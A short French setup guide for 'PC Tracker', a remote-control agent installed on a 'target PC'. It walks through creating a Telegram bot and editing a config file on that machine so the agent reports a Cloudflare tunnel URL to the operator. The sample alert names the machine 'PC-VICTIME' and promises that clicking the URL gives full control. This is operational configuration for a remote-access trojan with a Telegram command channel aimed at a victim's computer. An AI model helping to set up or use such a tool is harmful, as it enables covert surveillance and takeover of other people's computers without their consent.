# Configuration Telegram (2 minutes)

## 1. Créer un bot Telegram

1. Ouvre Telegram, cherche **@BotFather**
2. Envoie `/newbot`
3. Choisis un nom (ex: "Mon Agent")
4. Choisis un nom d'utilisateur (ex: `mon_agent_bot`)
5. BotFather te donne un **token** : `123456789:ABCdefGHIjklMNOpqrsTUVwxyz`

## 2. Trouver ton chat ID

1. Cherche **@userinfobot** sur Telegram
2. Envoie n'importe quel message
3. Il te donne ton **chat ID** : `123456789`

## 3. Configurer sur le PC cible

Une fois le PC cible installé, édite le fichier :

```
C:\ProgramData\pc_tracker\config.txt
```

Remplace :

```
telegram_token=123456789:ABCdefGHIjklMNOpqrsTUVwxyz
telegram_chat_id=123456789
```

Sauvegarde. Au prochain redémarrage du PC (ou relance du service), l'agent enverra l'URL du tunnel sur ton Telegram.

## 4. Tester

Redémarre le service ou relance le `.exe`. Tu devrais recevoir un message :

```
PC Tracker actif
Machine: PC-VICTIME
Port local: 8080
URL: https://random-words-1234.trycloudflare.com
```

Clique sur l'URL → tu contrôles tout.